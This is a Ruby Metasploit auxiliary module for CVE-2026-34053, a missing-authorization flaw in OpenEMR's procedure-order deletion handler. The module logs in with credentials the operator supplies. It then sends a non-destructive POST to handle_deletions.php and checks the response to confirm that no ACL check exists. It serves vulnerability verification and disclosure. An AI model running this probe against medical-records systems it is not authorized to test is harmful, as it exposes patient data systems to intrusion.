class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Procedure Order Deletion Missing Authorization',
        'Description' => %q{
          Missing authorization (CWE-862) in interface/forms/procedure_order/handle_deletions.php
          in OpenEMR prior to 8.0.0.3. The AJAX deletion endpoint performs no ACL check, so any
          authenticated user regardless of role can reach the procedure-order deletion handler.
          The patched version adds AclMain::aclCheckCore('admin','super'). This module confirms
          the missing-authorization attack surface non-destructively: it only verifies the endpoint
          is reachable/executes for the authenticated user (via its CSRF error response) and never
          submits a delete action.
        },
        'Author' => [
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-34053']
        ],
        'DisclosureDate' => 'Mar 24, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default'])
      ]
    )
  end

  def authenticate
    site = datastore['SITE']
    username = datastore['USERNAME']
    password = datastore['PASSWORD']

    print_status("Fetching login page to initialize session...")
    login_page_uri = normalize_uri(target_uri.path, 'interface', 'login_screen.php')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => login_page_uri,
      'vars_get' => {
        'site' => site
      }
    )

    unless res
      print_error("Connection failed while fetching login page")
      return nil
    end

    print_status("Authenticating as #{username}...")
    auth_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => auth_uri,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => username,
        'clearPass' => password,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error("Connection failed during authentication")
      return nil
    end

    # OpenEMR login returns 302 -> main.php?token_main on success; detect failure by markers.
    unless [200, 301, 302, 303].include?(res.code)
      print_error("Authentication failed (unexpected HTTP #{res.code})")
      return nil
    end
    if res.headers['Location'].to_s.include?('login_screen.php') ||
       res.headers['Location'].to_s.include?('error=1') ||
       res.body.to_s.include?('login_screen.php')
      print_error("Authentication failed")
      return nil
    end

    print_good("Authentication successful")
    true
  end

  def check_vulnerability
    site = datastore['SITE']
    handler_uri = normalize_uri(target_uri.path, 'interface', 'forms', 'procedure_order', 'handle_deletions.php')

    print_status("Probing deletion handler reachability (no delete action sent): #{handler_uri}")

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => handler_uri,
      'headers' => {
        'X-Requested-With' => 'XMLHttpRequest'
      },
      'vars_post' => {
        'action' => ''
      }
    )

    unless res
      print_error("Connection failed while probing deletion handler")
      return false
    end

    body = res.body.to_s
    body_lower = body.downcase

    print_status("Status: #{res.code}  Length: #{body.length} bytes")
    print_line("=" * 60)
    print_line(body[0, 800])
    print_line("=" * 60)

    if res.code == 404 || body_lower.include?('not found')
      print_error("NOT CONFIRMED: endpoint does not exist")
      return false
    end

    if body_lower.include?('login_screen.php') ||
       body_lower.include?('access denied') ||
       body_lower.include?('not authorized') ||
       body_lower.include?('acl check failed')
      print_error("NOT CONFIRMED: request rejected by auth/ACL gate")
      return false
    end

    if body_lower.include?('csrf') ||
       body_lower.include?('error') ||
       body.include?('"success"') ||
       (res.code == 200 && body.strip.length < 200)
      print_good("CONFIRMED: handler reachable/executing for this role with no authorization gate")
      print_good("CVE-2026-34053 missing-authorization surface confirmed (non-destructive)")

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "OpenEMR procedure order deletion handler accessible without ACL check"
      )

      return true
    end

    print_error("NOT CONFIRMED: handler response inconclusive")
    false
  end

  def run
    print_status("Target: #{rhost}:#{rport}  User: #{datastore['USERNAME']}")

    unless authenticate
      print_error("Failed to authenticate to OpenEMR")
      return
    end

    check_vulnerability
  end
end